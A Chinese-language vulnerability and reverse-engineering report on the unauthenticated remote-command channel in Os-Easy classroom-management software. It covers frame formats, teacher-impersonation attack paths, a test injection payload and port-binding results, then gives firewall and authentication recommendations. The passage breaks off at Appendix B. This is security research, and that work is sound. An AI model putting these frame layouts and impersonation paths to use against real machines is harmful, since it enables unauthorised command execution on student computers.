# 远程命令（link_ycml）完整链路逆向报告

> 目标：教师端「远程命令」从 UI 发起 → 网络下发 → 学生端执行 的全链路。
> 证据等级：`shipped-artifact`（REA 6.8.0 + Ghidra 12.1.3，样本 SHA256 见各节）+ 附录 B/C 的**动态实测**。
> 报告日期：2026-11-07（初版）/ **2026-11-08 追加附录 C**。

> **⚠ 附录 C 是本报告当前最严重的一条结论**：`MMPC.exe`（Windows 服务、`SYSTEM` 权限）的
> **UDP 9030** 绑在 `0.0.0.0` + `::` 通配地址上，**不校验来源、不校验凭证**，只凭一个 JSON
> `{"type":"..."}` 就能驱动 19 条系统级命令。已实测从**本机 LAN 网卡 IP**（等价于内网另一台主机）
> 发 `{"type":"start-teacher"}` 成功拉起 `Teacher.exe`。见 §C。

---

> **配套文档**：`reports/remotecommand/20_MMPC_9030_COMMANDS.md`（19 条 9030 报文的可直接复制清单 + 实测手册 +
> 恢复/回滚清单），配套工具 `tools/mmpc9030_gui.py`（Python 3.8 / tkinter+ttk vista 主题）。

## 0. TL;DR —— 一句话链路

```
Teacher.exe  RemoteCommandDlg(FUN_005a2ee0 建表 / FUN_005a3de0 响应 "Execute")
   └─ 拼参数表 {Path, Para, Tag}  → JSON 文本
        └─ FUN_00583230 → MainLogic!SetRemoteCommand(FUN_10075250)
             └─ 报文 = [uint32 消息码 0x0d][JSON 文本]   (FUN_1003f850 + FUN_10099650)
                  └─ FUN_1009e070 发出（MMPC 组播通道）
─────────────────── 网络 ───────────────────
StudentLogic.dll  收到 0x0d → 解析 JSON 进全局参数表 → 触发 Student.exe 注册的槽
   └─ Student.exe!FUN_00493a80(param_1 == 0x0d)   ← boost::signals2 signal<void(Command)>
        └─ std::thread(FUN_004a64f0)
             ├─ 读参数表：Path / Para / Tag
             ├─ if (Path 里含 "cmd.exe")  → SYS_RunCommand(Para, Tag) → cmd.exe /k <Para>, nShowCmd=Tag
             └─ else                      → SYS_RunProcess(Path, Para, Tag) → ShellExecuteW(Path, Para, …, Tag)
                  └─ systemoper.dll!FUN_10007580 / FUN_100073c0
             └─ FUN_004a7410 → StudentLogic!ReturnCommandCall（回执）
```

---

## 1. 教师端：对话框与数据模型

### 1.1 UI 入口

| 项 | 值 |
|---|---|
| 功能键 | `link_ycml` = **远程命令**（`skin/MainInterface.xml` 权威标签） |
| 窗体类 | `RemoteCommandDlg`（`Teacher.exe!FUN_0055a830`，66 B，仅引用类名字符串） |
| 主构造函数 | `Teacher.exe!FUN_005a2ee0`（15,949 chars 伪代码，`0x5a2ee0`） |
| 事件处理器 | `Teacher.exe!FUN_005a3de0`（37,463 chars，DuiLib `Notify` 控件事件总入口） |

### 1.2 控件绑定（`FUN_005a2ee0` 开头，`FindControl` 序列）

实测：`0x5A3030` 起连续 `push <wchar*>` + `add ecx,0x2c` + `call [0x6E3604]`（`FindControl`），
返回值依次写入成员偏移：

| 顺序 | 控件名 | 成员偏移 | 语义 |
|---|---|---|---|
| 1 | `Path` | `+0x548` | 命令路径（可执行程序全路径） |
| 2 | `PathRename` | `+0x54c` | 该命令的重命名（仅教师端显示/列表用） |
| 3 | `PathPara` | `+0x550` | 命令行参数 |
| 4 | `WindowSize` | `+0x554` | 窗口方式（→ 线路字段 `Tag`，见 §1.4） |
| 5 | `ListCommand` | `+0x558` | 命令列表（`CListUI`） |
| 6 | `ListDate` | `+0x55c` | 列表日期列 |

### 1.3 内置默认命令（两条）

`FUN_005a2ee0` 在同一函数内用 `push <key>` / `push <value>` 构造参数表条目
（字符串位于 `.rdata`，`Teacher.exe` `.rdata` VA `0x672000` raw `0x271200`）：

| 记录 | 键 | 值字符串 | VA | 压栈点 |
|---|---|---|---|---|
| ① | `Path` | `C:\Windows\System32\cmd.exe` | `0x6C2484` | `0x5A3100` |
| ① | `Path` | （键名） | `0x6C247C` | `0x5A311C` |
| ② | `Rename` | `yuanchengzhuxiao` | `0x6C24A8` | `0x5A314C` |
| ② | `Rename` | （键名） | `0x6C24A0` | `0x5A31C5` |
| ② | `Para` | `shutdown -f -l` | `0x6C24C4` | `0x5A3208` |
| ② | `Para` | （键名） | `0x6C24BC` | `0x5A3224` |
| ② | `Tag` | （默认 `0`） | `0x6C24D4` | `0x5A3262` |
| ③ | `Path` / `Rename` / `Para` / `Tag` | `RemoteCommandDlg.cpp_RemoteShutdownApplication` | `0x6C24FC` / `0x6C2538` | `0x5A345E` / `0x5A3507` / `0x5A3566` / `0x5A35A4` |

> **结论**：教师端的命令条目就是一个**参数表（name → value）**，键名固定为
> `Path` / `Rename` / `Para` / `Tag`。`Rename` 只在教师端本地使用（学生端字符串表里没有），
> `Path` / `Para` / `Tag` 三个键会被序列化后下发。

### 1.4 `Tag` 是什么

- 教师端 UI 上对应 **`WindowSize`（窗口方式）** 下拉框；
- 学生端读取时 `FUN_004d9090()` **按 int 取值**，日志打印为 `[Student][nWndSize]:%d`（`0x587EA6`）；
- 最终作为 `ShellExecuteW` 的 `nShowCmd` 参数透传（见 §3）。
- 默认值 `0` ⇒ `SW_HIDE` ⇒ **cmd 窗口隐藏**，即"静默执行"。

### 1.5 发送动作

`FUN_005a3de0` 中控件名 `"Execute"` 的点击分支：

```c
if (控件名 == "Execute") {
    *(this + 0x543) = 1;          // 置"执行中"标志
    FUN_0044dbe0();               // 把 +0x528/+0x52c/+0x530 三个编辑框内容写入参数表
    FUN_00583230();               // → MainLogic!SetRemoteCommand
}
```

自定义命令分支（`ListCommand` 的 `itemselect` 回填后）走同一组构造器
`FUN_005c57a0 / FUN_005c56c0 / FUN_005c6200 / FUN_005c5bb0 / FUN_005c5af0 / FUN_004102b0`
逐个字段追加，最终 `FUN_00418330()` 取出序列化文本 → `FUN_00583230()` 发送。
（`FUN_005c5xxx` 家族未逐条反编译，按调用形态判定为"参数表 → JSON 文本"的序列化链。）

### 1.6 本地缓存

| 文件 | 说明 |
|---|---|
| `RemoteCommand.cache` | 教师端自定义命令列表持久化（`FUN_005a60c0` 读写，3,832 chars） |
| `mac.cache` | 学生机 MAC 缓存（与命令内容无关） |

---

## 2. 发送端：`MainLogic!SetRemoteCommand`

| 项 | 值 |
|---|---|
| 导出名 | `SetRemoteCommand` |
| 导出 thunk | `MainLogic.dll!0x10019c10`（460 B） |
| 实现 | `MainLogic.dll!FUN_10075250`（6,041 B） |
| 调用者 | `Teacher.exe!FUN_00583230`（1,543 B，`LoadLibrary+GetProcAddress` 薄封装） |

### 2.1 消息码映射

```c
local_24 = 0x0d;                      // 默认：自定义远程命令
if (param_1 == 1) local_24 = 0x27;    // 远程注销
if (param_1 == 2) local_24 = 0x28;    // 远程关机
if (param_1 == 4) local_24 = 0x29;    // 远程重启
// 注意：没有 param_1 == 3
```

### 2.2 报文构造

```c
if (param_1 == 2 || param_1 == 4) {   // 关机 / 重启
    // 用 rapidjson 包一层：{"text": <提示文字>, "second": <延迟秒数>}
    // 键名由 MainLogic 内部字符串 "text" / "second" 给出
}
FUN_10016740(buf, L"RemoteCommand");   // 通道/话题标识
FUN_1003f850(buf, &local_24);          // [uint32 消息码]
FUN_10099650(buf, pvVar1, sVar3);      // [JSON 文本]
FUN_1009e070(*(this + 0x30), buf, len);// 发送
log("[MainLogic][StartRemoteCommand]:%s", ...);
```

**线路格式：`[uint32 消息码][JSON 文本]`**

| 消息码 | 方向 | payload |
|---|---|---|
| `0x0d` | 教师 → 学生 | **原始 JSON**：`{"Path":…, "Para":…, "Tag":<int>}` |
| `0x27` | 教师 → 学生 | 远程注销（无 payload 依赖） |
| `0x28` | 教师 → 学生 | `{"text":<提示>, "second":<秒>}` |
| `0x29` | 教师 → 学生 | `{"text":<提示>, "second":<秒>}` |

---

## 3. 接收端：学生进程的分派

### 3.1 分派入口 `Student.exe!FUN_00493a80`

函数体 `0x493a80 – 0x4967bd`（11,582 B）。**无直接 caller**——它是
`boost::signals2::signal<void(StudentImplDefines::Command)>` 的一个 slot，
由 `Student.exe!FUN_0049d230`（主窗口 `OnCreate`，35,676 chars）在初始化时注册：

```c
local_410 = FUN_00493a80;                       // slot
puVar2   = FUN_00480850(…, local_410, …);       // boost::bind 包装
FUN_00477300(*puVar2, …);                       // signal.connect(slot)
```

> 旁证：`Student.exe` 含有完整的 `boost::signals2` 模板 RTTI 串，
> 形如 `signal<void(StudentImplDefines::Command)>`、`slot<void(Command)>`
> （`.data` 段 `0x1E9xxx` 区，共 6 条）。

`FUN_00493a80` 按 `param_1`（`Command` 枚举值）分派：

```c
if (param_1 == 0x0d) {  // 自定义远程命令
    local = FUN_004a64f0;
    std::thread(…);      // FUN_00480940 / FUN_00477120 创建线程后执行
}
else if (param_1 == 0x27) { local = FUN_004a64b0; … }   // 远程注销
else if (param_1 == 0x28) { local = FUN_004a6a30; … }   // 远程关机
else if (param_1 == 0x17) { … }
else if (param_1 == 0x10) { local = FUN_004a0e50; … }
```

`FUN_004a64f0` 的取址点为 `0x4959f9` 与 `0x495a35`（证据 `ev_f3852943…`）。

### 3.2 参数表读取 API（学生端）

| 函数 | 语义 |
|---|---|
| `FUN_004d8150` | 重置参数迭代器 |
| `FUN_004d9e50(key)` | `has(key)` |
| `FUN_004d8940(key)` | `seek(key)` |
| `FUN_004d95b0` | 当前成员 → `std::string` |
| `FUN_004d9090` | 当前成员 → `int` |

即：报文 JSON 被解析成一个**具名参数容器**，业务代码按名字取值。

---

## 4. 执行体：`Student.exe!FUN_004a64f0`

引用字符串（证据 `ev_f879ca42…`）：

| 字符串 | VA | 引用点 |
|---|---|---|
| `ReStart` | `0x587E1C` | `0x4a6529` |
| `[Student][StartRemoteCommand]:%s` | `0x587E30` | `0x4a65a0` |
| `[Student][nWndSize]:%d` | `0x587EA6` | `0x4a6829` |
| `cmd.exe` | `0x587EE0` | `0x4a68af` |
| `[Student][nCallBack]:%d` | `0x587EF0` | `0x4a692a` |

参数键（`.rdata` 实测，相邻排布 `0x587E80 – 0x587EA4`）：

| 键 | VA | 引用点 | 用途 |
|---|---|---|---|
| `Path` | `0x587E80` | `0x4a6693` | 程序路径 → `local_110` |
| `Para` | `0x587E90` | — | 参数 → `local_194` |
| `Tag` | `0x587EA0` | `0x4a67e3` | 窗口方式（int）→ `nWndSize` |

核心判定：

```c
iVar3 = CDuiString::Find(Path, L"cmd.exe", 0);
if (iVar3 == -1)
     FUN_004a7570(Path, Para, Tag);     // → systemoper!SYS_RunProcess
else
     FUN_004a74d0(Para, Tag);           // → systemoper!SYS_RunCommand
```

两个薄封装（证据 `ev_a3be6430…`）：

```c
FUN_004a74d0(p1, p2)     : LoadLibraryW(L"systemoper.dll");
                           fp = GetProcAddress(h, "SYS_RunCommand");
                           return fp ? fp(p1, p2) : 5;
FUN_004a7570(p1, p2, p3) : LoadLibraryW(L"systemoper.dll");
                           fp = GetProcAddress(h, "SYS_RunProcess");
                           return fp ? fp(p1, p2, p3) : 5;
```

**这直接回答了"默认 cmd.exe，也可以改成别的可执行程序"**：
学生端拿 `Path` 去比对是否包含 `cmd.exe`，
- **包含** ⇒ 走控制台命令语义（`SYS_RunCommand`，只把 `Para` 当命令串）；
- **不包含** ⇒ 走任意程序语义（`SYS_RunProcess`，`Path` 当程序、`Para` 当参数）。

### 4.1 回执

`FUN_004a7410`（证据：dump `0x4a7410`）：

```c
h  = LoadLibraryW(L"StudentLogic.dll");
fp = GetProcAddress(h, "ReturnCommandCall");
(*fp)(…);        // 通过 std::function 传回执行结果
```

`StudentLogic!ReturnCommandCall` = `0x1002f040` → `FUN_10087ab0`，
后者内部 `local_24 = 0xd` 构造回执并投递（与下行执行同码，方向相反）。

### 4.2 关机 / 注销分支

| 码 | 函数 | 行为 |
|---|---|---|
| `0x27` | `FUN_004a64b0` | `FUN_004829a0(); FUN_004a7410(); FUN_004a9660(0,0)` → `ExitWindowsEx(6,0)` 注销 |
| `0x28` | `FUN_004a6a30` | 读 `{"text","second"}`：`second==0` → `FUN_004a9750()`（`SYS_RunCommand("shutdown -s -t 1")` 立即关机）；否则 `SetTimer(hwnd,2,second*1000)` 延时，并弹 DuiLib `Tip` 显示 `text` |
| — | `FUN_004a9660(char)` | `ExitWindowsEx(6,0)`（注销）或 `ExitWindowsEx(0xd,0)`（关机/重启），先 `AdjustTokenPrivileges(SeShutdownPrivilege)` |

---

## 5. 执行原语：`systemoper.dll`

| 项 | 值 |
|---|---|
| 样本 | `samples/os-easy/systemoper.dll`，134,144 B |
| SHA256 | `099ec51ee81669ee5f569805aec162b252a6b9b616e5d7e4614307e7593ea20c` |
| ImageBase | `0x10000000` |
| PDB | `systemoper.pdb` |

### 5.1 导出（11 个，证据 `ev_6afda65e…` / `ev_96c3a0ae…`）

| 导出名 | 地址 | 转发 |
|---|---|---|
| `SYS_RunProcess` | `0x10008f60` | `FUN_100073c0` |
| `SYS_RunCommand` | `0x10008f80` | `FUN_10007580` |
| `SYS_Shutdown` | `0x10008f40` | `FUN_10006fb0` |
| `SYS_LockScreen` | `0x10009010` | — |
| `SYS_Login` | `0x10009030` | — |
| `SYS_AddToDomainSvr` | `0x10009050` | — |
| `SYS_UnJoinDomain` | `0x10009070` | — |
| `SYS_GetDllFilePath` | `0x10008fa0` | — |
| `SYS_GetModuleFilePath` | `0x10008fc0` | — |
| `SYS_InternetSynchro` | `0x10009000` | — |
| `SYS_ServerSynchro` | `0x10008fe0` | — |

导出均为薄 thunk（证据 `ev_d762c742…`）。

### 5.2 `SYS_RunCommand` → `FUN_10007580`（证据 `ev_455f22e7…`）

```c
// 在栈上拼 "/k " + param_1
ShellExecuteW(NULL, L"open", L"cmd.exe", L"/k <param_1>", NULL, param_2 /*nShowCmd*/);
if ((INT_PTR)ret < 0x21)
    log("[...][ERROR][%s,%d]RunCommon faild,error code: %d", …);
```

> 注意是 **`cmd.exe /k`**（执行后保留窗口）而不是 `/c`。
> `nShowCmd = param_2`，来自线路字段 `Tag`；默认 `0`(SW_HIDE) 所以看不到窗口。

### 5.3 `SYS_RunProcess` → `FUN_100073c0`（证据 `ev_455f22e7…`）

```c
if (param_1 == NULL) { log("RunProcess pwProcessPath is NULL"); return 5; }
if (*param_1 == 0)   return 2;
if (!FUN_10007360(param_1)) return 3;       // 文件存在性校验
OpenProcessToken(GetCurrentProcess(), 0xf01ff, &hTok);   // 提权准备（结果未使用）
// 构造 STARTUPINFO（lpDesktop = L"WinSta0\\Default", cb = 0x44, wShowWindow = param_3）
//   但该结构最终没有传给 CreateProcess —— 是残留代码
ShellExecuteW(NULL, L"open", param_1 /*路径*/, param_2 /*参数*/, NULL, param_3 /*nShowCmd*/);
return 1;
```

**关键结论**：两条路径最终都是 `ShellExecuteW`，**不是 `CreateProcess`**。
因此：
- 没有 `cmd /c` 包装，也没有输出重定向 —— 命令输出学生端看不到，也不会回传；
- 子进程继承交互式桌面 `WinSta0\Default`，即以当前登录用户身份、在可见桌面上运行；
- 返回码语义：`1` 成功 / `2` 空路径 / `3` 文件不存在 / `5` 参数为空或 DLL 加载失败。

---

## 6. 完整时序

```
[教师] RemoteCommandDlg::OnClick("Execute")
   ├ 读控件 Path/PathPara/WindowSize
   ├ 组装参数表 {Path, Para, Tag}
   ├ 序列化为 JSON 文本
   └ FUN_00583230 → MainLogic!SetRemoteCommand(0)
        ├ code = 0x0d
        ├ buf = [0x0000000d][{"Path":…,"Para":…,"Tag":…}]
        └ FUN_1009e070 → MMPC 组播
────────────────────────────
[学生] StudentLogic.dll 网络层收到话题 "RemoteCommand"
   ├ 校验/解析 [uint32 code][json]
   ├ 填充全局参数容器
   └ 触发 boost::signals2 signal<void(Command)>(0x0d)
        └ Student.exe!FUN_00493a80(0x0d)
             └ std::thread → FUN_004a64f0
                  ├ has/seek "Path" → Path
                  ├ has/seek "Para" → Para
                  ├ has/seek "Tag"  → Tag (int)
                  ├ if (Path 含 "cmd.exe")
                  │     SYS_RunCommand(Para, Tag) → cmd.exe /k <Para>, SW=Tag
                  │ else
                  │     SYS_RunProcess(Path, Para, Tag) → ShellExecuteW(Path, Para, SW=Tag)
                  └ FUN_004a7410 → ReturnCommandCall(结果)   // 回执
```

---

## 7. 实证证据表

| 事实 | 方法 | Evidence |
|---|---|---|
| systemoper.dll 11 个导出 | `list_procedures`（systemoper.dll） | `ev_6afda65e…` / `ev_96c3a0ae…` |
| 导出 thunk 转发关系 | `analyze_function` | `ev_d762c742…` |
| `SYS_RunCommand`/`SYS_RunProcess` 内部实现 | `analyze_function` | `ev_455f22e7…` |
| Student.exe 会话基线 | `open_binary`（sha256 `b97a03a0…`） | — |
| `FUN_00493a80` 被哪些地址引用 | `xrefs @0x493a80` | `ev_c9a38a1b…` |
| `FUN_00493a80` 所属函数边界 | `resolve_containing_procedure` | `ev_4d1570df…` |
| `FUN_004a64f0` 的引用点 | `xrefs @0x4a64f0` | `ev_f3852943…` |
| `FUN_004a64f0` 完整反编译 | `analyze_function` | `ev_a3be6430…` / `ev_59e00bf6…` |
| `FUN_004a64f0` 引用字符串集合 | `analyze_function`（references） | `ev_f879ca42…` |
| `FUN_004a64f0` 参数键 xref | `xrefs @0x587ea0` | `ev_b8a23264…` |
| 参数表读取 API 语义 | `analyze_function` | `ev_0878e8ae…` |
| `onMessage`/分派表（旁证） | dump `outputs/student/decompiled.jsonl` | — |
| 教师端对话框控件/默认条目 | dump `outputs/teacher/decompiled.jsonl` + 原始字节 `0x5A3030–0x5A32C0` | — |

---

## 8. 尚未逐指令钉死的点

1. **教师端 JSON 序列化函数**（`FUN_005c5xxx` 家族）未逐个反编译；
   键名 `Path`/`Para`/`Tag` 由"学生端按名读取" + "教师端同名 ASCII 串压栈"双向推定。
2. **MMPC 中间段**：`FUN_1009e070` 之后到学生 `StudentLogic` 收包之间的组播细节，
   引用既有 `reports/mmpc/01_FULL_REVERSE.md`，本次未逐字复核。
3. **`0x29`（远程重启）** 在 `FUN_00493a80` 中未见分支（只有 `0x0d/0x10/0x17/0x27/0x28`），
   可能由 `StudentLogic` 内部或另一分派器处理，待查。
4. `ReturnCommandCall` / `FUN_10087ab0` 的回执投递语义只到"构造 `0x0d` 并投递"这一层，
   其目标（UI 状态栏 vs 教师端回执）未逐指令确认。

---

## 9. 安全与运维提示

- **无输出回传**：`ShellExecuteW` 不重定向 stdout/stderr，教师端拿不到命令输出。
- **静默执行**：默认 `Tag=0`（`SW_HIDE`），控制台窗口不可见，学生端只有日志 `[Student][StartRemoteCommand]:%s`。
- **用户态权限**：以当前登录用户身份运行，无提权动作（`OpenProcessToken` 的 token 未被使用）。
- **`cmd.exe /k`**：命令执行完窗口会保留（隐藏状态下无感），不像 `/c` 那样自动退出。
- **可任意程序**：`Path` 只要不含字面量 `cmd.exe` 就会被直接 `ShellExecuteW`
  执行，等价于"教师端可远程拉起学生机任意程序"；路径不存在直接返回 3 不执行。

---

# 附录 A：传输层、来源校验与跨机伪造（三问）

> 证据来源：REA 6.8.0 + Ghidra 12.1.3，全部为 shipped-artifact 静态证据。

## A.1 传输层：TCP（WebSocket），不是 UDP

| 角色 | 方向 | 证据 |
|---|---|---|
| 教师端 | **WebSocket 服务端**（boost::beast），`AcceptEx`/`accept` 被动接受连接，**不主动外连** | `MainLogic.dll` 无 `connect` 语义；`accept_op`/`response_op`/`write_msg_op` 及全套 Beast 错误串；`WebSocket Server port:%d` @`0x10157971` |
| 学生端 | **WebSocket 客户端**，主动连 `remote_ip:port` | `[StudentLogic][GetDataFromTeacher]_TalkbackClient.Start[local_ip:%s][remote_ip:%s][port:%d]` @`0x1023B6B8`，xref `0x100799E9`；`websocket client status connect:%d` @`0x1023846C` |

**应用层帧**（`MainLogic!FUN_10099cd0`，逐学生各造一份拷贝）：
```
[uint32 payload_len][uint32 msg_code][JSON 文本]
```
> `FUN_10075250`（`SetRemoteCommand`）：先 `FUN_1003f850(buf,&code)` 追加消息码，再 `FUN_10099650(buf,json,len)` 追加 JSON；
> `FUN_10099cd0` 在 payload 前写入 4 字节长度；`FUN_1009e070` 遍历 `this+0xf0`（每元素=一个学生通道）逐个入队 `FUN_100a0610(this+0x68,…)`。

**学生端分派器帧头**（`StudentLogic!FUN_10076160`，16 字节头 + 两段变长体）：
```
[uint32 总长][cmd][f1][f2][lenA][A 段][JSON]
```
与 `reports/mmpc` 记录的 `[cmd][f1][f2][len][data]` 同族。

**UDP 旁路不承载远程命令**：组播/UDP 仅用于「校验/发现/点名」，且带自有标识：
- `[Veriy]multicast ip:%s,port:%d` @`0x1023EAF8`（`FUN_10067EE0`）
- `FUN_1008E960` 是 UDP 探测/发现：`socket()` → `bind(0.0.0.0, port+10)`（失败递增重试）→ `select`+`recvfrom`，只接受**源端口 == 目标端口**的回包 → `FUN_10019210` 处理
- `MMPC` 的 UDP 协议要求 `vender_id == "oseasy.mmc.udp"`

## A.2 来源校验：应用层没有身份认证

已排除（全量字符串 + API 扫描）：
- 报文内**不含** MAC / 会话 ID / 签名 / 随机数 / 时间戳票据 —— `FUN_10099cd0` 只写长度前缀，payload 原样。
- 无 `token` / `password` / 挑战应答类校验字符串。
- 无应用层 `TLS/SSL`：无证书、无 `ws://`（明确是明文 `ws`），`Authorization`/`Authorizing` 仅来自 Boost/HTTP 库内部。
- 分派器 `FUN_10076160` 只看 `cmd/f1/f2` 三个整型就决定分支，**不校验发送者身份**。

存在的“弱约束”（都不是身份认证）：
- MMPC UDP 的 `vender_id` 字段（固定串，可伪造）。
- 网络拓扑本身：学生端是客户端，正常只与教师建立连接，因此默认只可能收到来自该连接的数据。

## A.3 跨机伪造：可行，但受“可到达性”约束

**最后一跳已确认可执行**：注入帧 → `FUN_10076160` 分派 → `StudentLogic` 经导出 `ReturnCommandCall`（`0x1002f040`，保存 `std::function` 回调）→ `Student.exe!FUN_00493A80`（`cmd == 0x0d` 起线程）→ `FUN_004a64f0` → `systemoper.dll` → `SYS_RunCommand`（`cmd.exe /k`）/ `SYS_RunProcess`（`ShellExecuteW`）。进程权限 = Student.exe 权限（普通用户、交互式桌面 `WinSta0\Default`，**无提权**）。

三条可行路径，按现实难度排列：

| # | 路径 | 前置条件 | 难度 | 证据强度 |
|---|---|---|---|---|
| 1 | **冒充教师端**，让 B 主动连过来 | 改 B 的教师地址（`MutiTeacherIp`/`argv[1]`），或在二层冒充教师 IP/端口 | 中 | 强（学生端为客户端、地址来自配置） |
| 2 | **直连 B 的本地 WS 监听口**注入伪造帧 | 端口确实绑 `0.0.0.0` 且无认证（已实测），但该通道**不向教师消息队列投递** | ~~低~~ → **不可执行** | 强（静态 + 实测双重排除，见 A.3.1） |
| 3 | 改 B 的 `MutiTeacherIp` 后等 B 心跳连到攻击者 | 能写 B 的配置（需已有管理权限） | 中 | 强 |

### A.3.1 路径 2 的实测与静态双重排除

**实测环境**：GitHub Actions `windows-latest`（Windows Server 2022，管理员），完整版 Os-Easy 教学软件，
`Student.exe` 以正常方式启动；探针脚本 `portcheck.py` + 工作流 `.github/workflows/portcheck.yml`
（仓库 `NYSkyfox/Os-Easy`，workflow id `410470642`；成功运行 `42390262424` / `42391018892`）。

**(1) 绑定地址与可达性 —— 之前唯一的静态未知点，现已闭合**

```
TCP  0.0.0.0:5039   LISTENING   pid=Student.exe
TCP  0.0.0.0:5099   LISTENING   pid=Student.exe
UDP  0.0.0.0:8045                       LissHelper.exe
```

| 端口 | 绑定 | loopback 连接 | LAN IP 连接 | 判定 |
|---|---|---|---|---|
| 5039 | `0.0.0.0` | 成功 0.002 s | 成功 0.000 s | `WILDCARD - reachable from other hosts` |
| 5099 | `0.0.0.0` | 成功 0.000 s | 成功 0.002 s | `WILDCARD - reachable from other hosts` |

端口号与静态分析逐字吻合：`FUN_10080230` 的 `push 0x13EB`(=5099) / `push 0x13AF`(=5039)。
监听进程是 `Student.exe` 本体（`StudentLogic.dll` 被加载进去，不是独立进程）。

**(2) WebSocket 握手无任何认证**

```
127.0.0.1:5039 -> HTTP/1.1 101 Switching Protocols
lan:5039       -> HTTP/1.1 101 Switching Protocols
127.0.0.1:5099 -> HTTP/1.1 101 Switching Protocols
lan:5099       -> HTTP/1.1 101 Switching Protocols
```

从 LAN 地址发起、不带 token/Cookie/自定义头，服务端直接 `101`。握手后服务端**不主动推送任何数据**
（`server_push_len = 0`），即它不发送 hello/注册帧。

**(3) 32 次注入全部无执行**

8 种帧变体 × 2 个端口 × 2 条路径（loopback / LAN）：

| 变体 | 帧形态 |
|---|---|
| `bin_nolen` f0 / f1 / f0f1 | `[u32 cmd][u32 f1][u32 f2][u32 lenA][A][JSON]`（无外层长度） |
| `bin_len` | 同上，但前置 `[u32 总长]` |
| `text_json` | 纯 JSON 文本帧（opcode 0x1） |
| `text raw` | 同上（另一构造路径，验证编码差异） |
| `json_in_A` | JSON 放在 A 段，尾段为空 |
| `bare_json` | 二进制帧里直接放 JSON |

载荷：`cmd=0x0D`、`Path=C:\Windows\System32\cmd.exe`、`Para=echo PWNED> %TEMP%\oe_inject_marker.txt`、`Tag=0`。
判据：marker 文件（`%TEMP%`/`%USERPROFILE%`/`C:\Windows\Temp`/`AppData\Local\Temp` 全搜）+ 新派生进程（ctypes Toolhelp 快照比对，排除探针自身进程）。
结果：**32/32 `marker=False`，无任何新派生进程**。

**(4) 静态解释：该通道不接入教师消息队列**

教师消息的**唯一**出口是：
```
StudentLogic+0xbc 队列
  └ FUN_1001ce60  = try_pop（返回 false 表示空）
  └ FUN_1002f290  = payload = *(this+4)+4
  └ FUN_10076160  = 62 路分派（cmd/f1/f2 → 具体处理）
```
由 `SetTimer` 回调 `FUN_1008D760` → `FUN_10083D20` 定时泵出（`*(this+0x3D8)==timerId && *(this+0x70)!=0` 时取队列）。

而 5039/5099 的 WS 连接协程 `FUN_100F7540`（853 B，含日志 `[%d] websocket connected`）
与 `FUN_100F790D`（断开处理，含 `[%d] client websocket disconnect!`）只有
`while (!session->closed) { read; write; }` 这一层，**没有任何向 `+0xbc` 入队的路径**。

佐证：
- `StudentLogic` 导出 `SendToWeb`(`0x1002F0C0`)、`SendMsgToWebClient`(`0x1002F090`)、`SetUiEx`(`0x1002F0E0`)，均转发到 `FUN_10089460`/`FUN_10089270`/`FUN_1008A670`（本机 UI 侧），
  `FUN_10089270` 里出现键名 `"context"` —— 与 `Student.exe` 侧的 `type`/`context`/`name` 报文字段同族，是 **UI 通道**特征。
- `FUN_10082110` 的日志字符串是 `StudentLogic::MultiClient_InitWebSocketServer`，产物存 `+0x360`，端口来自配置 —— 明确是**给 MultiClient 用的本机 IPC**。
- `FUN_1008F150`（卸载/清理）逐个销毁 `+0x3A0`/`+0x35C`/`+0x358`/`+0x360`/`+0x338`/`+0x33C` 六个对象并 `KillTimer`，说明它们同属"本机服务"族，与教师连接无关。
- 程序自带 `nwjs-v0.12.3-win-ia32` 前端 —— 这些 WS 口正是给本地 Web UI 用的。

**结论**：5039/5099 = **本机 UI / MultiClient IPC**，端口虽对外开放且完全无认证，但**不是教师命令入口**，
向它注入"远程命令"帧不会触发任何执行。真正能执行远程命令的只有**教师→学生那条出站 WS 连接**（路径 1/3）。

> 安全性提示依然成立：把这两个口暴露在网络上等于把本机 UI IPC 暴露出去（可能被用于伪造 UI 状态、干扰界面），
> 但**不等于可远程执行命令**。

## A.4 防御建议

1. 用防火墙把学生机的入站 5039/5099（本机 UI/MultiClient IPC）限制为 `127.0.0.1`；9030（MMPC）限制为本机。
2. 禁止学生机之间互通，并**把学生访问教师端口的方向做 IP 白名单**（这是唯一能执行命令的通道，路径 1/3 都靠它）。
3. 教师端启用 WS 握手阶段的学生身份校验（当前完全缺失）。
4. 加固 `Student.exe` 的 `ReturnCommandCall` 回调：对 `cmd` 白名单 + 校验连接对端 IP 与配置的教师 IP 一致。
5. 若必须收紧，可把 `SYS_RunProcess` 的 `ShellExecuteW` 改为固定路径白名单（需改 `systemoper.dll`，无签名）。

## A.5 本附录用到的 REA 证据

| 事实 | 操作 | evidence |
|---|---|---|
| `WS2_32` 按序号导入（#2=bind/#13=listen/#1=accept/#23=socket） | 自写 PE 导入表解析（Ghidra 同源） | — |
| `bind` 的 10 个调用点 | `find_xrefs_to_name("WS2_32.DLL::Ordinal_2")` | `ev_f8d27926…` |
| `listen` 唯一调用点 `0x1003823F`（`FUN_10038210`，105 B） | `find_xrefs_to_name("WS2_32.DLL::Ordinal_13")` + `resolve_containing_procedure` | `ev_875e4d26…` / `ev_2ab28137…` |
| `accept` 唯一调用点 `0x10031274` | `find_xrefs_to_name("WS2_32.DLL::Ordinal_1")` | `ev_e8fb6eda…` |
| `FUN_1008E960` = UDP 探测，`bind(0.0.0.0, port+10)` | `procedure_pseudo_code` | `ev_515165ad…` |
| `FUN_100E7330` = 建 WS 服务端（无 IP 字面量） | `procedure_pseudo_code` | 见正文章节 |
| `"0.0.0.0"` 唯一 xref 属 UDP 校验器 | `FUN_1008FCB0` 伪代码 | — |
| `FUN_1001CE60` = `+0xbc` 队列 try_pop；`FUN_1002F290` = 取 payload | `batch_decompile` | `ev_1e43741d…` |
| `FUN_100F7540` / `FUN_100F790D` = WS 连接/断开协程，**无入队** | `resolve_containing_procedure` + `batch_decompile` | `ev_e3993ea4…` / `ev_ded37ffa…` |
| `[%d] websocket connected` 在 `0x100F778B`（属 `FUN_100F7540`） | `xrefs @0x10244598` | `ev_75ed6832…` |
| `SendToWeb` / `SendMsgToWebClient` / `SetUiEx` 均转发到本机 UI 侧 | `batch_decompile` | `ev_2c80408f…` |
| `FUN_1008F150` 统一销毁 6 个本机服务对象 + KillTimer | `procedure_pseudo_code` | `ev_313d4f26…` |
| StudentLogic 全部 `WebSocket*` 字符串清单 | `search_strings("WebSocket")` | `ev_3b258856…` |
| 实测：端口/绑定/握手/32 次注入 | GitHub Actions run `42391018892`（artifact `portcheck_output`） | 非 REA，见 A.3.1 |

---

# 附录 B：实测方法与可复现步骤

仓库 `NYSkyfox/Os-Easy`（private），两个文件：

